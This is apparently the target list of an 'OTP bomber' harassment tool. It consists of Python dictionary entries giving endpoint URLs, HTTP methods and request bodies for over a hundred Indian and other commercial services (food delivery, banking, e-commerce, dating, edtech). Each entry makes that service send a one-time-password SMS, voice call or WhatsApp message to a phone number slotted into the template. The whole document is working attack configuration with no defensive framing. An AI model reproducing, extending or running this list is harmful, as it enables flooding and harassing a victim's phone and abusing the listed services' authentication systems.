    {'name': 'Shiprocket WhatsApp', 'url': 'https://shiprocket.in/api/v2/otpgenerate', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Blinkit WhatsApp', 'url': 'https://blinkit.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Oyorooms WhatsApp', 'url': 'https://oyorooms.com/api/v1/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Zomato Call', 'url': 'https://zomato.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Zomato SMS', 'url': 'https://zomato.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Oyorooms SMS', 'url': 'https://oyorooms.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Pharmeasy WhatsApp', 'url': 'https://pharmeasy.in/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Swiggy Call', 'url': 'https://swiggy.com/api/v1/auth/otpsend', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': '1Mg WhatsApp', 'url': 'https://1mg.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Goibibo WhatsApp', 'url': 'https://goibibo.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Myntra Call', 'url': 'https://myntra.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Blinkit Call', 'url': 'https://blinkit.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Cred Call', 'url': 'https://cred.club/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Tatacapital WhatsApp', 'url': 'https://tatacapital.com/gw/login-register/v1/sendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phone":"{phone}","countryCode":"91"}}},
    {'name': 'Dmart SMS', 'url': 'https://dmart.ready.in/v3/auth/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"phoneNumber":"{phone}","otpType":"voice"}}},
    {'name': 'Bigbasket WhatsApp', 'url': 'https://bigbasket.com/v1/user/otplogin', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobile":"{phone}"}}},
    {'name': 'Rapido SMS', 'url': 'https://rapido.bike/api/v3/user/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},
    {'name': 'Nykaa WhatsApp', 'url': 'https://nykaa.com/api/v2/auth/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"number":"{phone}","otpOnCall":true}}},
    {'name': 'Makemytrip WhatsApp', 'url': 'https://makemytrip.com/api/v2/login/sendotp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': lambda phone: {{"mobileNumber":"{phone}"}}},            
    {"name": "Swiggy Call", "url": "https://profile.swiggy.com/api/v3/app/request_call_verification", "method": "POST", "body": {"mobile": "{no}"}},
    {"name": "Myntra Voice", "url": "https://www.myntra.com/gw/mobile-auth/voice-otp", "method": "POST", "body": {"mobile": "{no}"}},
    {"name": "Flipkart Voice", "url": "https://www.flipkart.com/api/6/user/voice-otp/generate", "method": "POST", "body": {"mobile": "{no}"}},
    {"name": "Amazon Voice", "url": "https://www.amazon.in/ap/signin", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": "phone={no}&action=voice_otp"},
    {"name": "Paytm Voice", "url": "https://accounts.paytm.com/signin/voice-otp", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Zomato Voice", "url": "https://www.zomato.com/php/o2_api_handler.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": "phone={no}&type=voice"},
    {"name": "MakeMyTrip Voice", "url": "https://www.makemytrip.com/api/4/voice-otp/generate", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Goibibo Voice", "url": "https://www.goibibo.com/user/voice-otp/generate/", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Ola Voice", "url": "https://api.olacabs.com/v1/voice-otp", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Uber Voice", "url": "https://auth.uber.com/v2/voice-otp", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "KPN WhatsApp", "url": "https://api.kpnfresh.com/s/authn/api/v1/otp-generate?channel=AND&version=3.2.6", "method": "POST", "body": {"notification_channel": "WHATSAPP", "phone_number": {"country_code": "+91", "number": "{no}"}}},
    {"name": "Lenskart SMS", "url": "https://api-gateway.juno.lenskart.com/v3/customers/sendOtp", "method": "POST", "body": {"phoneCode": "+91", "telephone": "{no}"}},
    {"name": "NoBroker SMS", "url": "https://www.nobroker.in/api/v3/account/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": "phone={no}&countryCode=IN"},
    {"name": "PharmEasy SMS", "url": "https://pharmeasy.in/api/v2/auth/send-otp", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Wakefit SMS", "url": "https://api.wakefit.co/api/consumer-sms-otp/", "method": "POST", "body": {"mobile": "{no}"}},
    {"name": "Byjus SMS", "url": "https://api.byjus.com/v2/otp/send", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Hungama OTP", "url": "https://communication.api.hungama.com/v1/communication/otp", "method": "POST", "body": {"mobileNo": "{no}", "countryCode": "+91", "appCode": "un"}},
    {"name": "Meru Cab", "url": "https://merucabapp.com/api/otp/generate", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": "mobile_number={no}"},
    {"name": "Doubtnut", "url": "https://api.doubtnut.com/v4/student/login", "method": "POST", "body": {"phone_number": "{no}", "language": "en"}},
    {"name": "PenPencil", "url": "https://api.penpencil.co/v1/users/resend-otp?smsType=1", "method": "POST", "body": {"organizationId": "5eb393ee95fab7468a79d189", "mobile": "{no}"}},
    {"name": "Snitch", "url": "https://mxemjhp3rt.ap-south-1.awsapprunner.com/auth/otps/v2", "method": "POST", "body": {"mobile_number": "+91{no}"}},
    {"name": "BeepKart", "url": "https://api.beepkart.com/buyer/api/v2/public/leads/buyer/otp", "method": "POST", "body": {"phone": "{no}", "city": 362}},
    {"name": "ShipRocket", "url": "https://sr-wave-api.shiprocket.in/v1/customer/auth/otp/send", "method": "POST", "body": {"mobileNumber": "{no}"}},
    {"name": "GoKwik", "url": "https://gkx.gokwik.co/v3/gkstrict/auth/otp/send", "method": "POST", "body": {"phone": "{no}", "country": "in"}},
    {"name": "NewMe", "url": "https://prodapi.newme.asia/web/otp/request", "method": "POST", "body": {"mobile_number": "{no}", "resend_otp_request": True}},
    {"name": "Smytten", "url": "https://route.smytten.com/discover_user/NewDeviceDetails/addNewOtpCode", "method": "POST", "body": {"phone": "{no}", "email": "test@example.com"}},
    {"name": "CaratLane", "url": "https://www.caratlane.com/cg/dhevudu", "method": "POST", "body": {"query": "mutation {SendOtp(input: {mobile: \"{no}\",isdCode: \"91\",otpType: \"registerOtp\"}) {status {message code}}}"}},
    {"name": "BikeFixup", "url": "https://api.bikefixup.com/api/v2/send-registration-otp", "method": "POST", "body": {"phone": "{no}", "app_signature": "4pFtQJwcz6y"}},
    {"name": "WellAcademy", "url": "https://wellacademy.in/store/api/numberLoginV2", "method": "POST", "body": {"contact_no": "{no}"}},
    {"name": "Tinder", "url": "https://api.gotinder.com/v2/auth/sms/send?auth_type=sms&locale=ru", "method": "POST", "body": {"phone_number": "91{no}"}},
    {"name": "Youla", "url": "https://youla.ru/web-api/auth/request_code", "method": "POST", "body": {"phone": "+91{no}"}},
    {"name": "Ivi", "url": "https://api.ivi.ru/mobileapi/user/register/phone/v6", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": {"phone": "91{no}"}},
    {"name": "ICQ", "url": "https://www.icq.com/smsreg/requestPhoneValidation.php", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": {"msisdn": "91{no}", "locale": "en", "k": "ic1rtwz1s1Hj1O0r", "r": "45559"}},
    {"name": "Redbus", "url": "https://m.redbus.in/api/getOtp?number={no}&cc=91&whatsAppOpted=false", "method": "GET"},
    {"name": "Newton", "url": "https://my.newtonschool.co:443/api/v1/user/otp/?registration=true", "method": "POST", "body": {"phone": "+91{no}"}},
    {"name": "JioMart", "url": "https://www.jiomart.com/mst/rest/v1/session/initiate/using_mobileno_n_otp?mobile_no={no}", "method": "GET"},
    {"name": "Meesho", "url": "https://www.meesho.com/api/v1/user/login/request-otp", "method": "POST", "body": {"phone_number": "{no}"}},
    {"name": "Tastes2Plate", "url": "https://webapi.tastes2plate.com/app/new-login", "method": "POST", "body": {"mobile": "{no}", "device_type": "web"}},
    {"name": "Tradgo", "url": "https://tradgo.in/appapi4/Forgot_password_new/getOtp", "method": "POST", "body": {"mobile": "{no}"}},
    {"name": "Samsung", "url": "https://www.samsung.com/in/api/v1/sso/otp/init", "method": "POST", "body": {"user_id": "{no}"}},
    {"name": "Nykaa Fashion", "url": "https://www.nykaafashion.com/webscripts/api/otp/generate", "method": "POST", "body": {"customer_mobile": "{no}"}},
    {"name": "Brevistay", "url": "https://www.brevistay.com/cst/app-api/login", "method": "POST", "body": {"is_otp": 1, "mobile": "{no}", "is_password": 0}},
    {"name": "Shopsy", "url": "https://www.shopsy.in/api/1/action/view", "method": "POST", "body": {"actionRequestContext": {"type": "LOGIN_IDENTITY_VERIFY", "loginIdPrefix": "+91", "loginId": "{no}", "loginType": "MOBILE", "verificationType": "OTP", "screenName": "LOGIN_V4_MOBILE"}}},
    {"name": "Royal Challengers", "url": "https://shop.royalchallengers.com/api/customer/login", "method": "POST", "body": {"utype": "Online", "mobile": "{no}"}},
    {"name": "Docon", "url": "https://docon.co.in/api/v1/user/online-login", "method": "POST", "body": {"mobileNumber": "{no}"}},
    {"name": "Dhurina", "url": "https://intapi.dhurina.net/api/send_otp", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Rappi", "url": "https://services.mxgrability.rappi.com/api/rappi-authentication/login/whatsapp/create", "method": "POST", "body": {"country_code": "+91", "phone": "{no}"}},
    {"name": "TrulyMadly", "url": "https://app.trulymadly.com/api/auth/mobile/v1/send-otp", "method": "POST", "body": {"mobile": "{no}", "locale": "IN"}},
    {"name": "Apna", "url": "https://production.apna.co/api/userprofile/v1/otp/", "method": "POST", "body": {"mobile": "{no}", "hash_type": "play_store"}},
    {"name": "Swipe", "url": "https://app.getswipe.in/api/user/mobile_login", "method": "POST", "body": {"mobile": "{no}", "resend": True}},
    {"name": "Country Delight", "url": "https://api.countrydelight.in/api/v1/customer/requestOtp", "method": "POST", "body": {"mobile": "{no}", "platform": "Android", "mode": "new_user"}},
    {"name": "Rapido", "url": "https://customer.rapido.bike/api/otp", "method": "POST", "body": {"mobile": "{no}"}},
    {"name": "BetterHalf", "url": "https://api.betterhalf.ai/v2/auth/otp/send/", "method": "POST", "body": {"mobile": "{no}", "isd_code": "91"}},
    {"name": "Mpokket", "url": "https://web-api.mpokket.in/registration/sendOtp", "method": "POST", "body": {"mobile": "{no}"}},
    {"name": "Snapdeal", "url": "https://m.snapdeal.com/sendOTP", "method": "POST", "body": {"purpose": "LOGIN_WITH_MOBILE_OTP", "mobileNumber": "{no}"}},
    {"name": "Dream11", "url": "https://www.dream11.com/auth/passwordless/init", "method": "POST", "body": {"phoneNumber": "{no}", "templateName": "default", "channel": "sms", "flow": "SIGNIN"}},
    {"name": "Unacademy", "url": "https://unacademy.com/api/v3/user/user_check/?enable-email=true", "method": "POST", "body": {"country_code": "IN", "phone": "{no}", "otp_type": 1, "send_otp": True}},
    {"name": "Shemaroo", "url": "https://www.shemaroome.com/users/resend_otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": "mobile_no=%2B91{no}"},
    {"name": "Cossouq", "url": "https://www.cossouq.com/mobilelogin/otp/send", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": "mobilenumber={no}&otptype=register"},
    {"name": "Otpless", "url": "https://user-auth.otpless.app/v2/lp/user/transaction/intent/e51c5ec2-6582-4ad8-aef5-dde7ea54f6a3", "method": "POST", "body": {"mobile": "{no}", "selectedCountryCode": "+91"}},
    {"name": "MyHubble", "url": "https://api.myhubble.money/v1/auth/otp/generate", "method": "POST", "body": {"phoneNumber": "{no}", "channel": "SMS"}},
    {"name": "Snapmint", "url": "https://api.snapmint.com/v1/public/sign_up", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Housing", "url": "https://login.housing.com/api/v2/send-otp", "method": "POST", "body": {"phone": "{no}", "country_url_name": "in"}},
    {"name": "RentoMojo", "url": "https://www.rentomojo.com/api/RMUsers/isNumberRegistered", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Khatabook", "url": "https://api.khatabook.com/v1/auth/request-otp", "method": "POST", "body": {"phone": "{no}", "app_signature": "wk+avHrHZf2"}},
    {"name": "Nykaa", "url": "https://www.nykaa.com/app-api/index.php/customer/send_otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": "mobile_number={no}&source=sms&platform=ANDROID&domain=nykaa"},
    {"name": "RummyCircle", "url": "https://www.rummycircle.com/api/fl/auth/v3/getOtp", "method": "POST", "body": {"phone": "{no}", "deviceName": "Android"}},
    {"name": "Animall", "url": "https://animall.in/zap/auth/login", "method": "POST", "body": {"phone": "{no}", "signupPlatform": "NATIVE_ANDROID"}},
    {"name": "Entri", "url": "https://entri.app/api/v3/users/check-phone/", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Cosmofeed", "url": "https://prod.api.cosmofeed.com/api/user/authenticate", "method": "POST", "body": {"phone": "{no}", "emailId": "user@example.com"}},
    {"name": "Aakash", "url": "https://antheapi.aakash.ac.in/api/generate-lead-otp", "method": "POST", "body": {"mobile_number": "{no}", "activity_type": "aakash-myadmission", "profile": "student"}},
    {"name": "Revv", "url": "https://st-core-admin.revv.co.in/stCore/api/customer/v1/init", "method": "POST", "body": {"phone": "{no}", "deviceType": "website"}},
    {"name": "Dehaat", "url": "https://oidc.agrevolution.in/auth/realms/dehaat/custom/sendOTP", "method": "POST", "body": {"phone": "{no}", "client_id": "kisan-app"}},
    {"name": "A23 Games", "url": "https://pfapi.a23games.in/a23user/signup_by_mobile_otp/v2", "method": "POST", "body": {"phone": "{no}", "signup": True}},
    {"name": "Spencers", "url": "https://jiffy.spencers.in/user/auth/otp/send", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "PaymeIndia", "url": "https://api.paymeindia.in/api/v2/authentication/phone_no_verify/", "method": "POST", "body": {"phone": "{no}", "uniqueReferCode": "S10ePIIrbH3"}},
    {"name": "ShoppersStop", "url": "https://www.shoppersstop.com/services/v2_1/ssl/sendOTP/OB", "method": "POST", "body": {"phone": "{no}", "type": "SIGNIN_WITH_MOBILE"}},
    {"name": "Hyuga", "url": "https://hyuga-auth-service.pratech.live/v1/auth/otp/generate", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Lifestyle", "url": "https://www.lifestylestores.com/in/en/mobilelogin/sendOTP", "method": "POST", "body": {"signInMobile": "{no}", "channel": "sms"}},
    {"name": "PokerBaazi", "url": "https://nxtgenapi.pokerbaazi.com/oauth/user/send-otp", "method": "POST", "body": {"phone": "{no}", "mfa_channels": "phno"}},
    {"name": "My11Circle", "url": "https://www.my11circle.com/api/fl/auth/v3/getOtp", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Mamaearth", "url": "https://auth.mamaearth.in/v1/auth/initiate-signup", "method": "POST", "body": {"phone": "{no}", "referralCode": ""}},
    {"name": "HomeTriangle", "url": "https://hometriangle.com/api/partner/xauth/signup/otp", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "HealthMug", "url": "https://api.healthmug.com/account/createotp", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "Vyapar", "url": "https://vyaparapp.in/api/ftu/v3/send/otp?country_code=91&mobile={no}", "method": "GET"},
    {"name": "Kredily", "url": "https://app.kredily.com/ws/v1/accounts/send-otp/", "method": "POST", "body": {"phone": "{no}"}},
    {"name": "TataMotors", "url": "https://cars.tatamotors.com/content/tml/pv/in/en/account/login.signUpMobile.json", "method": "POST", "body": {"phone": "{no}", "reqBody": "sendOtp"}},
    {"name": "Moglix", "url": "https://apinew.moglix.com/nodeApi/v1/login/sendOTP", "method": "POST", "body": {"phone": "{no}", "buildVersion": "24.0", "p": "android"}},
    {"name": "Stratzy", "url": "https://stratzy.in/api/web/whatsapp/sendOTP", "method": "POST", "body": {"phoneNo": "{no}"}},
    {"name": "Eka Care", "url": "https://auth.eka.care/auth/init", "method": "POST", "body": {"payload": {"allowWhatsapp": True, "mobile": "+91{no}"}, "type": "mobile"}},
    {"name": "Servetel", "url": "https://api.servetel.in/v1/auth/otp", "method": "POST", "headers": {"Content-Type": "application/x-www-form-urlencoded"}, "body": "mobile_number={no}"},
{'name': 'api.hotstar.com', 'url': 'https://api.hotstar.com/um/v3/users/037a0fe368304ec798c3a1480936a112/register?register-by=phone_otp', 'method': 'PUT', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['phone_number', 'country_prefix']"},
{'name': 'api.cloud.altbalaji.com', 'url': 'https://api.cloud.altbalaji.com/accounts/mobile/verify?domain=IN', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['phone_number', 'country_code', 'platform', 'exp']"},
{'name': 'us-central1-vootdev.cloudfunctions.net', 'url': 'https://us-central1-vootdev.cloudfunctions.net/usersV3/v3/checkUser', 'method': 'POST', 'headers': {'Content-Type': 'application/json;charset=UTF-8'}, 'data': "REDACTED; fields=['type', 'mobile', 'countryCode']"},
{'name': 'apiv2.sonyliv.com', 'url': 'https://apiv2.sonyliv.com/AGL/1.6/A/ENG/WEB/IN/CREATEOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['channelPartnerID', 'mobileNumber', 'country', 'timestamp']"},
{'name': 'mobile.medplusindia.com', 'url': 'https://mobile.medplusindia.com/mobilemvc/profile/register.mbl', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded'}, 'data': "REDACTED; fields=['firstName', 'lastName', 'emailId', 'password', 'confirmpwd', 'mobileNumber', 'SESSIONID', 'isCordova', 'isPhonepeSwitch']"},
{'name': 'webapi.apollo247.com', 'url': 'https://webapi.apollo247.com/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['operationName', 'variables', 'mobileNumber', 'loginType', 'query']"},
{'name': 'getinstacash.in', 'url': 'https://getinstacash.in/sell/getData.php', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['mobile']"},
{'name': 'www.fbbonline.in', 'url': 'https://www.fbbonline.in/customer/account/GenerateOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['validate_otp']"},
{'name': 'grofers.com', 'url': 'https://grofers.com/v2/accounts/', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded'}},
{'name': 'm.snapdeal.com', 'url': 'https://m.snapdeal.com/signupCompleteAjax', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['j_mobilenumber', 'agree', 'j_confpassword', 'journey', 'numberEdit', 'swp', 'j_fullname']"},
{'name': 'www.zomato.com', 'url': 'https://www.zomato.com/webroutes/auth/login', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['country_id', 'phone', 'verification_type', 'method']"},
{'name': 'www.cuemath.com', 'url': 'https://www.cuemath.com/api/v4/parents/', 'method': 'POST', 'headers': {'Content-Type': 'application/JSON'}, 'data': "REDACTED; fields=['intl_mobile', 'phone', 'email', 'full_name', 'place_id', 'timezone', 'detail_source', 'form_fields']"},
{'name': 'www.dream11.com', 'url': 'https://www.dream11.com/graphql/mutation/pwa/register', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['query', 'variables', 'email', 'mobileNumber', 'password']"},
{'name': 'doubtnut.com', 'url': 'https://doubtnut.com/api/v1/user/login', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded'}},
{'name': 'user.vedantu.com', 'url': 'https://user.vedantu.com/user/preLoginVerification', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['email', 'phoneCode', 'phoneNumber', 'ver']"},
{'name': 'unacademy.com', 'url': 'https://unacademy.com/api/v3/user/user_check/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['phone', 'country_code', 'otp_type', 'email', 'send_otp', 'is_un_teach_user']"},
{'name': 'bcas-prod.byjusweb.com', 'url': 'https://bcas-prod.byjusweb.com/api/send-otp', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded'}, 'data': "REDACTED; fields=['page']"},
{'name': 'www.careers360.com', 'url': 'https://www.careers360.com/ajax/no-cache/user/otp-send', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['method', 'uid']"},
{'name': 'webapi.cansell.in', 'url': 'https://webapi.cansell.in/api/User/SignUp', 'method': 'POST', 'headers': {'Content-Type': 'application/json;charset=UTF-8'}, 'data': "REDACTED; fields=['name', 'surname', 'email', 'phone', 'password']"},
{'name': '1.rome.api.flipkart.com', 'url': 'https://1.rome.api.flipkart.com/1/action/view', 'method': 'POST', 'headers': {'Content-Type': 'application/json; charset=utf-8'}, 'data': "REDACTED; fields=['mobile']"},
{'name': 'img1a.flixcart.com', 'url': 'https://img1a.flixcart.com/batman-returns/batman-returns/p/images/logo_lite-cbb357.png', 'method': 'GET'},
{'name': 'accounts.paytm.com', 'url': 'https://accounts.paytm.com/v2/api/register', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['email', 'mobile', 'loginPassword', 'csrfToken', 'redirectUri', 'clientId', 'scope', 'state', 'responseType', 'theme', 'dob_agreement']"},
{'name': 'ogonn.in', 'url': 'https://ogonn.in/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['mobile']"},
{'name': 'digital.aakash.ac.in', 'url': 'https://digital.aakash.ac.in/mkt-signup-otp-verify', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['mobileval', 'otp']"},
{'name': 'www.swiggy.com', 'url': 'https://www.swiggy.com/mapi/auth/signup', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['name', 'email', 'password', 'referral_code', 'mobile', '_csrf']"},
{'name': 'www.limeroad.com', 'url': 'https://www.limeroad.com/auth/get_uuid_v2?ajax=true&ret=https://www.limeroad.com/myaccount/orders?ajax=true&mobileOnly=false&doAction=', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded'}, 'data': "REDACTED; fields=['authenticity_token', 'user_id']"},
{'name': 'www.cilory.com', 'url': 'https://www.cilory.com/app/w/auth/soft', 'method': 'POST', 'headers': {'Content-Type': 'application/json;charset=UTF-8'}, 'data': "REDACTED; fields=['mobile']"},
{'name': 'login.web.ajio.com', 'url': 'https://login.web.ajio.com/api/auth/accountCheck', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['emailId']"},
{'name': 'login.web.ajio.com', 'url': 'https://login.web.ajio.com/api/auth/signupSendOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['firstName', 'login', 'password', 'genderType', 'mobileNumber', 'requestType']"},
{'name': 'digital.aakash.ac.in', 'url': 'https://digital.aakash.ac.in/signup-otp-verify', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['mobileval']"},
{'name': 'in.bookmyshow.com', 'url': 'https://in.bookmyshow.com/pwa/api/uapi/otp/send', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['channel', 'subChannel', 'details', 'phone', 'origin']"},
{'name': 'www.bigbasket.com', 'url': 'https://www.bigbasket.com/mapi/v4.0.0/member-svc/otp/send/', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['identifier']"},
{'name': 'cod.flomattress.com', 'url': 'https://cod.flomattress.com/api/otp', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['store']"},
{'name': 'm.banggood.in', 'url': 'https://m.banggood.in/index.php?com=login&t=sendMtSms&c=api', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded'}, 'data': "REDACTED; fields=['countryPhoneCode', 'type', 'verifyCode']"},
{'name': 'api.lenskart.com', 'url': 'https://api.lenskart.com/v2/customers/sendOtp', 'method': 'POST', 'headers': {'Content-Type': 'application/json;charset=UTF-8'}, 'data': "REDACTED; fields=['telephone']"},
{'name': 'www.urbanclap.com', 'url': 'https://www.urbanclap.com/api/v2/growth/profile/generateOTP', 'method': 'POST', 'headers': {'Content-Type': 'application/json;charset=UTF-8'}, 'data': "REDACTED; fields=['country_id', 'phone', 'isd_code', 'phone_wo_isd', 'device_type']"},
{'name': 'www.quikr.com', 'url': 'https://www.quikr.com/core/sendOtp?_t=0e2ed2ef8cff0015a917b9cf98ccaea3', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded;charset=UTF-8'}, 'data': "REDACTED; fields=['CSRFKey', 'CSRFValue', 'token', 'v3']"},
{'name': 'www.kotak.com', 'url': 'https://www.kotak.com/811-savingsaccount-ZeroBalanceAccount/811/save-home-mobile.action?source=VKYCIL&banner=ILVKYClaunch&pubild=VKYClaunchmailer_1696_&SWNToken=1603857481489&flw=vkyc', 'method': 'POST', 'headers': {'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8'}, 'data': "REDACTED; fields=['cust_email', 'cust_mobile', 'cust_political_disclaimer', 'cust_fatca_disclaimer']"},
{'name': 'www.kotak.com', 'url': 'https://www.kotak.com/811-savingsaccount-ZeroBalanceAccount/811/resend-otp0on-call.action?SWNToken=1603857646468&flw=vkyc', 'method': 'POST'},
{'name': 'mapi.makemytrip.com', 'url': 'https://mapi.makemytrip.com/ext/web/pwa/isUserRegistered?region=in&language=eng&currency=inr', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['loginId', 'type', 'version', 'countryCode']"},
{'name': 'accounts.olacabs.com', 'url': 'https://accounts.olacabs.com/api/login', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['mobileNumber', 'dialingCode', 'countryCode', 'headers', 'verificationId', 'captchaInfo', 'gcaptcha', 'fingerPrint', 'storageId']"},
{'name': 'mybookings.easemytrip.com', 'url': 'https://mybookings.easemytrip.com/MyBooking/RegisterNewUser/', 'method': 'POST', 'headers': {'Content-Type': 'application/json; charset=UTF-8'}},
{'name': 'www.oyorooms.com', 'url': 'https://www.oyorooms.com/api/pwa/generateotp?locale=en', 'method': 'POST', 'headers': {'Content-Type': 'application/text/plain;charset=UTF-8'}, 'data': "REDACTED; fields=['phone', 'country_code', 'nod']"},
{'name': 'api.dominos.co.in', 'url': 'https://api.dominos.co.in/loginhandler/forgotpassword', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['lastName', 'mobile', 'firstName']"},
{'name': 'api.pizzahut.io', 'url': 'https://api.pizzahut.io/v1/otp/generate', 'method': 'POST', 'headers': {'Content-Type': 'application/json; charset=utf-8'}, 'data': "REDACTED; fields=['phone']"},
{'name': 'online.kfc.co.in', 'url': 'https://online.kfc.co.in/OTP/ResendOTPToPhoneForLogin?ts=1604560285228', 'method': 'POST', 'headers': {'Content-Type': 'application/json;charset=UTF-8'}, 'data': "REDACTED; fields=['phoneNumber', 'AuthorizedFor', 'Resend']"},
{'name': 'consumer-apis.burgerking.in', 'url': 'https://consumer-apis.burgerking.in/api/v1/user/signUp', 'method': 'POST', 'headers': {'Content-Type': 'application/json'}, 'data': "REDACTED; fields=['phone_no']"},
